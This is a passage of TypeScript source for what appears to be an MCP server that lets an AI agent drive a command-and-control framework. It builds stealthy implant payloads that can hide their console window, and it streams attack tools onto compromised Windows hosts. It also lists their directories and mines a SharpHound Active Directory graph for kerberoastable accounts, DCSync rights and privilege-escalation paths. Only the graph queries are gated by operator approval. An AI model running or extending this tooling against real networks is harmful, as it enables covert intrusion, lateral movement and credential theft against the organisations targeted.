          .array(z.enum(["https", "wss", "tcp"]))
          .min(1)
          .describe("Ordered transports; failover follows this order"),
        https_port: z.number().int().min(1).max(65535).optional().describe("Default 8443"),
        wss_port: z.number().int().min(1).max(65535).optional().describe("Default 8443"),
        tcp_port: z.number().int().min(1).max(65535).optional().describe("Default 4444"),
        https_path: z.string().optional().describe("Default /api/v2/beacon"),
        wss_path: z.string().optional().describe("Default /ws"),
        sleep: z.number().int().min(1).max(3600).optional().describe("Default 10"),
        jitter: z.number().int().min(0).max(90).optional().describe("Default 20"),
        kill_date: z.number().int().optional().describe("Epoch ms, 0 = never"),
        tls_verify: z.boolean().optional().describe("Default false"),
        hidden_console: z
          .boolean()
          .optional()
          .describe("Patch the PE subsystem to GUI so the implant runs without a console window"),
        password: z
          .string()
          .min(4)
          .max(128)
          .optional()
          .describe("Derives the traffic key with PBKDF2-HMAC-SHA256 (210k iterations)"),
      },
    },
    async (input) => {
      const endpoints = input.transports.map((kind) => ({
        kind,
        host: input.host,
        port:
          kind === "https"
            ? (input.https_port ?? 8443)
            : kind === "wss"
              ? (input.wss_port ?? 8443)
              : (input.tcp_port ?? 4444),
        path:
          kind === "https"
            ? (input.https_path ?? "/api/v2/beacon")
            : kind === "wss"
              ? (input.wss_path ?? "/ws")
              : "",
        tls: kind !== "tcp",
      }));
      try {
        return ok(
          await c2("/api/payloads", {
            method: "POST",
            body: JSON.stringify({
              name: input.name,
              endpoints,
              sleep: input.sleep ?? 10,
              jitter: input.jitter ?? 20,
              kill_date: input.kill_date ?? 0,
              tls_verify: input.tls_verify ?? false,
              hidden_console: input.hidden_console ?? false,
              password: input.password ?? "",
            }),
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "delete_payload",
    {
      title: "Delete payload",
      description: "Remove a built artifact and its database record.",
      inputSchema: { payload_id: z.string() },
    },
    async ({ payload_id }) => {
      try {
        return ok(
          await c2(`/api/payloads/${encodeURIComponent(payload_id)}`, { method: "DELETE" }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  // -------------------------------------------------------------- toolbox

  tool(
    "list_toolbox",
    {
      title: "List toolbox",
      description:
        "Tool catalog scanned from TOOLS_DIR. Payloads are built clean; each available entry names the artifact that push_tool streams to a live session. Unavailable entries carry the reason (missing file, commercial-only, etc).",
      annotations: { readOnlyHint: true },
    },
    async () => {
      try {
        return ok(await c2("/api/tools"));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "verify_payload_password",
    {
      title: "Verify payload password",
      description:
        "Check a password against the stored PBKDF2 verifier for a password-protected payload. The plaintext is never stored, so this is the only way back in.",
      inputSchema: {
        payload_id: z.string(),
        password: z.string().min(1),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ payload_id, password }) => {
      try {
        return ok(
          await c2(`/api/payloads/${encodeURIComponent(payload_id)}/verify`, {
            method: "POST",
            body: JSON.stringify({ password }),
          }),
        );
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "push_tool",
    {
      title: "Push tool to target",
      description:
        "Stream a tool from the server toolbox over the live session to an absolute path on the target. The artifact travels as 512 KB push chunks (the core queues them; the agent writes each at its offset, truncates at the total and verifies SHA-256 on disk). Defaults to C:\\ProgramData\\rc\\tools\\<artifact>. Waits until every chunk settles and returns the verified result.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        tool_id: z.string().describe("Tool id from list_toolbox"),
        path: z
          .string()
          .optional()
          .describe(
            "Absolute target path (X:\\... or UNC). Defaults to C:\\ProgramData\\rc\\tools\\<artifact>; a trailing slash appends the artifact filename",
          ),
        timeout_seconds: z
          .number()
          .int()
          .min(5)
          .max(1800)
          .optional()
          .describe("Default 300"),
      },
    },
    async ({ sid, tool_id, path, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const body: Record<string, string> = { tool: tool_id };
        if (path) body.path = path;
        const r = await c2<{ ok: boolean; push: PushResult }>(
          `/api/sessions/${encodeURIComponent(real)}/push-tool`,
          { method: "POST", body: JSON.stringify(body) },
        );
        const outcome = await waitPush(real, r.push, timeout_seconds ?? 300);
        if (!outcome.ok) return fail(new Error(outcome.error));
        return ok({ ...r.push, verified: outcome.verified });
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "list_dir",
    {
      title: "List target directory",
      description:
        "Structured directory listing from the agent: name, dir flag, size, mtime (epoch ms), hidden flag. Waits for the task and returns parsed JSON, unlike run_command + wait_task.",
      inputSchema: {
        sid: z.string().describe("Session id or PC hostname from list_pcs"),
        path: z
          .string()
          .optional()
          .describe("Directory to list; empty returns the agent's working directory"),
        timeout_seconds: z.number().int().min(5).max(600).optional().describe("Default 120"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ sid, path, timeout_seconds }) => {
      try {
        const real = await resolveSid(sid);
        const args = path ? { path } : {};
        const t = await queueAndWait(real, "lsjson", args, timeout_seconds ?? 120);
        if (t.status !== "done") return fail(new Error(t.error || "listing failed"));
        return ok(JSON.parse(t.result));
      } catch (e) {
        return fail(e);
      }
    },
  );

  // -------------------------------------------------------------- other

  tool(
    "list_events",
    {
      title: "List events",
      description: "Audit trail: logins, queue_task, listener and payload actions, agent check-ins.",
      inputSchema: {
        limit: z.number().int().min(1).max(1000).optional().describe("Default 100"),
      },
      annotations: { readOnlyHint: true },
    },
    async ({ limit }) => {
      try {
        return ok(await c2(`/api/events?limit=${limit ?? 100}`));
      } catch (e) {
        return fail(e);
      }
    },
  );

  tool(
    "server_health",
    {
      title: "C2 health",
      description: "Reachability, version, session count and running listeners.",
      annotations: { readOnlyHint: true },
    },
    async () => {
      try {
        const health = await c2("/api/health");
        const sessions = await c2<{ count: number }>("/api/sessions");
        const listeners = await c2<{ listeners: { running: boolean }[] }>("/api/listeners");
        return ok({
          health,
          sessions: sessions.count,
          listeners_running: listeners.listeners.filter((l) => l.running).length,
        });
      } catch (e) {
        return fail(e);
      }
    },
  );

  // ---------------------------------------------------------- hound graph

  const approvalIdArg = z
    .string()
    .optional()
    .describe(
      "Approval id returned when this tool required operator approval. Approve the request in the HOUND GRAPH panel (MCP tab), then repeat the identical call with this id.",
    );

  // Every HOUND tool is authorized and audited before it touches graph data.
  // The core hashes tool+arguments, so the approval is bound to this exact
  // call; approval_id itself is stripped before hashing.
  const houndCall = async (
    toolName: string,
    args: Record<string, unknown>,
    approvalId: string | undefined,
    run: () => Promise<ToolResult>,
  ): Promise<ToolResult> => {
    try {
      const cleaned: Record<string, unknown> = {};
      for (const [k, v] of Object.entries(args)) if (v !== undefined) cleaned[k] = v;
      const decision = await houndAuthorize(toolName, cleaned, approvalId);
      if (decision.decision !== "allow") {
        const gate =
          decision.decision === "approval_required" || decision.decision === "approval_pending";
        return ok({
          status: decision.decision,
          tool: toolName,
          approval_id: decision.approval_id,
          reason: decision.reason,
          expires_time: decision.expires_time,
          message:
            decision.message ??
            decision.reason ??
            (decision.decision === "denied"
              ? "the HOUND authorization layer denied this call"
              : "operator approval is required before this call can run"),
          how_to_approve: gate
            ? `Operator: open STRIKE HOUND panel -> HOUND GRAPH tab -> MCP -> approval requests, approve ${decision.approval_id ?? "the request"}, then repeat the identical tool call with approval_id="${decision.approval_id ?? "<id>"}".`
            : undefined,
        });
      }
      return await run();
    } catch (e) {
      return fail(e);
    }
  };

  tool(
    "graph_search",
    {
      title: "HOUND graph search",
      description:
        "Search the Active Directory graph stored in the C2's local SharpHound snapshot: users, computers, groups, GPOs, OUs, domains and other AD objects by name, hostname or SID. Returns object ids with kind, domain, high-value flag and, for computers, live HOUND Client status joined from the C2 session store. Start here when the operator names an account or host and you need the object id for the other HOUND tools. If no snapshot has been imported the call fails with an explicit error instead of returning stale data.",
      inputSchema: {
        query: z.string().optional().describe("Name fragment, SAM account, hostname, UPN or SID"),
        kind: z
          .string()
          .optional()
          .describe("Restrict to one kind: User, Computer, Group, GPO, OU, Domain, Container, LocalGroup, …"),
        domain: z.string().optional().describe("Restrict to one AD domain, e.g. CORP.LOCAL"),
        highvalue: z.boolean().optional().describe("Only high-value / tier-zero objects"),
        limit: z.number().int().min(1).max(200).optional().describe("Default 25"),
        offset: z.number().int().min(0).optional(),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ query, kind, domain, highvalue, limit, offset, approval_id }) =>
      houndCall(
        "graph_search",
        { query, kind, domain, highvalue, limit, offset },
        approval_id,
        async () => {
          const qs = new URLSearchParams();
          if (query) qs.set("q", query);
          if (kind) qs.set("kind", kind);
          if (domain) qs.set("domain", domain);
          if (highvalue !== undefined) qs.set("highvalue", highvalue ? "1" : "0");
          qs.set("limit", String(limit ?? 25));
          if (offset !== undefined) qs.set("offset", String(offset));
          return ok(await c2(`/api/hound/objects?${qs.toString()}`));
        },
      ),
  );

  tool(
    "get_computer_information",
    {
      title: "Get AD computer information",
      description:
        "Full local SharpHound graph record for one AD computer: properties, live HOUND Client status and heartbeat, groups, logged-on sessions, inbound/outbound relationships (admin rights, sessions, ACLs) and security findings. Accepts a computer name, hostname, FQDN, SAM name or object id/SID from graph_search.",
      inputSchema: {
        computer: z
          .string()
          .min(1)
          .describe("Computer name, hostname, FQDN, SAM name or object id/SID"),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ computer, approval_id }) =>
      houndCall("get_computer_information", { computer }, approval_id, async () =>
        ok(await c2(`/api/hound/objects/${encodeURIComponent(computer)}`)),
      ),
  );

  tool(
    "get_user_information",
    {
      title: "Get AD user information",
      description:
        "Full local SharpHound graph record for one AD user: properties, group memberships, sessions on computers, privilege/control relationships (AdminTo, GenericAll, DCSync, WriteDacl, …), and security findings such as kerberoastable, AS-REP roastable, unconstrained delegation or SID history. Accepts a display name, SAM account, UPN or object id/SID from graph_search.",
      inputSchema: {
        user: z
          .string()
          .min(1)
          .describe("Display name, SAM account, UPN or object id/SID"),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ user, approval_id }) =>
      houndCall("get_user_information", { user }, approval_id, async () =>
        ok(await c2(`/api/hound/objects/${encodeURIComponent(user)}`)),
      ),
  );

  tool(
    "get_relationship_information",
    {
      title: "Get object relationships",
      description:
        "Paginated relationship edges for one AD object. direction=out lists edges from the object, in lists edges into it, both lists everything. Filter by relation name (MemberOf, HasSession, AdminTo, CanRDP, GenericAll, WriteDacl, DCSync, …). Each edge carries source, target, relation, category (membership/session/privilege/acl), properties and the other object's summary.",
      inputSchema: {
        object: z.string().min(1).describe("Object id, name, SAM account or hostname"),
        direction: z
          .enum(["in", "out", "both"])
          .optional()
          .describe("Edge direction relative to the object; default both"),
        rel: z.string().optional().describe("Only this relation, e.g. HasSession or AdminTo"),
        limit: z.number().int().min(1).max(1000).optional().describe("Default 200"),
        offset: z.number().int().min(0).optional(),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ object, direction, rel, limit, offset, approval_id }) =>
      houndCall(
        "get_relationship_information",
        { object, direction, rel, limit, offset },
        approval_id,
        async () => {
          const qs = new URLSearchParams();
          qs.set("direction", direction ?? "both");
          if (rel) qs.set("rel", rel);
          qs.set("limit", String(limit ?? 200));
          if (offset !== undefined) qs.set("offset", String(offset));
          return ok(
            await c2(`/api/hound/objects/${encodeURIComponent(object)}/relationships?${qs.toString()}`),
          );
        },
      ),
  );

  tool(
    "graph_path_analysis",
    {
      title: "Analyse graph attack paths",
      description:
        "Find BloodHound-style abusable paths from a source object to a target, or to the nearest high-value / tier-zero targets when target is omitted. Returns ranked paths with hop count, risk score, per-edge explanations and a narrative. This is explanatory analysis only: nothing is executed against any host or account. Requires operator approval by default.",
      inputSchema: {
        source: z.string().min(1).describe("Source object id, name, SAM account or hostname"),
        target: z
          .string()
          .optional()
          .describe("Target object; omit to analyse paths to high-value targets"),
        max_depth: z.number().int().min(1).max(12).optional().describe("Default 6"),
        limit: z.number().int().min(1).max(12).optional().describe("Paths to return; default 5"),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ source, target, max_depth, limit, approval_id }) =>
      houndCall(
        "graph_path_analysis",
        { source, target, max_depth, limit },
        approval_id,
        async () =>
          ok(
            await c2("/api/hound/path", {
              method: "POST",
              body: JSON.stringify({
                source,
                target: target ?? "",
                max_depth: max_depth ?? 6,
                limit: limit ?? 5,
              }),
            }),
          ),
      ),
  );

  tool(
    "get_client_status",
    {
      title: "Get HOUND Client status",
      description:
        "Live HOUND Client state for AD computers. With computer=… returns one computer's status (ACTIVE, OFFLINE, NOT REGISTERED, UNKNOWN), matched host key, last heartbeat and session details. Without it, returns the fleet report: per-status counts, per-computer rows, and checked-in HOUND Clients that have no matching AD computer.",
      inputSchema: {
        computer: z
          .string()
          .optional()
          .describe("One AD computer (name, hostname, SAM or id); omit for the whole fleet"),
        status: z
          .enum(["ACTIVE", "OFFLINE", "NOT REGISTERED", "UNKNOWN"])
          .optional()
          .describe("Filter the fleet report by client status"),
        query: z.string().optional().describe("Filter the fleet report by name, domain or host key"),
        limit: z.number().int().min(1).max(5000).optional().describe("Default 500"),
        offset: z.number().int().min(0).optional(),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ computer, status, query, limit, offset, approval_id }) =>
      houndCall(
        "get_client_status",
        { computer, status, query, limit, offset },
        approval_id,
        async () => {
          if (computer) {
            const d = await c2<{
              object: { id: string; kind: string; name: string; label: string; domain: string; host_key: string };
              client: unknown;
              client_status: string;
            }>(`/api/hound/objects/${encodeURIComponent(computer)}`);
            return ok({
              computer: {
                id: d.object.id,
                name: d.object.label || d.object.name,
                domain: d.object.domain,
                host_key: d.object.host_key,
              },
              client_status: d.client_status,
              client: d.client,
            });
          }
          const qs = new URLSearchParams();
          if (status) qs.set("status", status);
          if (query) qs.set("q", query);
          qs.set("limit", String(limit ?? 500));
          if (offset !== undefined) qs.set("offset", String(offset));
          return ok(await c2(`/api/hound/clients?${qs.toString()}`));
        },
      ),
  );

  tool(
    "get_security_findings",
    {
      title: "Get graph security findings",
      description:
        "Security findings derived from the local SharpHound AD graph: kerberoastable and AS-REP-roastable users, unconstrained delegation, DCSync rights, SID history and admin paths to high-value targets. Each finding explains the risk in plain language; none of them perform exploitation. Requires operator approval by default.",
      inputSchema: {
        severity: z.enum(["critical", "high", "medium", "low", "info"]).optional(),
        kind: z
          .string()
          .optional()
          .describe("Finding kind, e.g. kerberoastable_user or dcsync_rights"),
        subject_id: z.string().optional().describe("Only findings about this object id"),
        limit: z.number().int().min(1).max(500).optional().describe("Default 100"),
        offset: z.number().int().min(0).optional(),
        approval_id: approvalIdArg,
      },
      annotations: { readOnlyHint: true },
    },
    async ({ severity, kind, subject_id, limit, offset, approval_id }) =>
      houndCall(
        "get_security_findings",
        { severity, kind, subject_id, limit, offset },
        approval_id,
        async () => {
          const qs = new URLSearchParams();
          if (severity) qs.set("severity", severity);
          if (kind) qs.set("kind", kind);
          if (subject_id) qs.set("subject_id", subject_id);
          qs.set("limit", String(limit ?? 100));
          if (offset !== undefined) qs.set("offset", String(offset));
          return ok(await c2(`/api/hound/findings?${qs.toString()}`));
        },
      ),
  );

  tool(
    "get_graph_statistics",
    {
      title: "Get graph statistics",
      description:
        "Overview of the local SharpHound AD graph stored in the C2: object, edge and finding counts, objects by kind, edges by category, top relationship types, findings by severity, domains, data source (SharpHound (local)) and last-updated time. Use it to check whether graph data is loaded before other calls.",
      inputSchema: { approval_id: approvalIdArg },
      annotations: { readOnlyHint: true },
    },
    async ({ approval_id }) =>
      houndCall("get_graph_statistics", {}, approval_id, async () =>
        ok(await c2("/api/hound/stats")),
      ),
  );

  TOOL_NAMES.splice(0, TOOL_NAMES.length, ...names);
  return server;
}

async function main(): Promise<void> {
  if (process.argv.includes("--stdio")) {
    const server = buildServer();
    await server.connect(new StdioServerTransport());
    console.error(`[strikehound-mcp] stdio transport ready (${TOOL_NAMES.length} tools)`);
    return;
  }

  // Prime TOOL_NAMES before the first MCP session exists so /health can list
  // the tools as soon as the container is up.
  buildServer();

  const app = express();
  // Tool calls can carry a 16 MB file as base64 inside the JSON-RPC body.
  app.use(express.json({ limit: "32mb" }));

  const transports = new Map<string, StreamableHTTPServerTransport>();

  app.post("/mcp", async (req, res) => {
    try {
      const sidHeader = req.headers["mcp-session-id"];
      const sid = Array.isArray(sidHeader) ? sidHeader[0] : sidHeader;
      let transport = sid ? transports.get(sid) : undefined;

      if (!transport) {
        transport = new StreamableHTTPServerTransport({
          sessionIdGenerator: () => randomUUID(),
          onsessioninitialized: (id) => {
            transports.set(id, transport!);
          },
        });
        transport.onclose = () => {
          if (transport?.sessionId) transports.delete(transport.sessionId);
        };
        await buildServer().connect(transport);
      }

      await transport.handleRequest(req, res, req.body);
    } catch (err) {
      console.error("[strikehound-mcp] request error:", err);
      if (!res.headersSent) {
        res.status(500).json({
          jsonrpc: "2.0",
          error: { code: -32603, message: "internal error" },
          id: null,
        });
      }
    }
  });

  const sessionRequest = async (req: express.Request, res: express.Response) => {
    const sidHeader = req.headers["mcp-session-id"];
    const sid = Array.isArray(sidHeader) ? sidHeader[0] : sidHeader;
    const transport = sid ? transports.get(sid) : undefined;
    if (!transport) {
      res.status(400).json({ error: "unknown or missing mcp-session-id" });
      return;
    }
    await transport.handleRequest(req, res);
  };

  app.get("/mcp", sessionRequest);
  app.delete("/mcp", sessionRequest);
  app.get("/health", (_req, res) => {
    res.json({
      ok: true,
      service: "strikehound-mcp",
      version: "0.1.0",
      tools: TOOL_NAMES.length,
      tool_names: TOOL_NAMES,
    });
  });

  app.listen(PORT, "0.0.0.0", () => {
    console.error(`[strikehound-mcp] streamable HTTP on :${PORT} -> c2 ${C2_URL}`);
  });
}

main().catch((err) => {
  console.error("[strikehound-mcp] fatal:", err);
  process.exit(1);
});
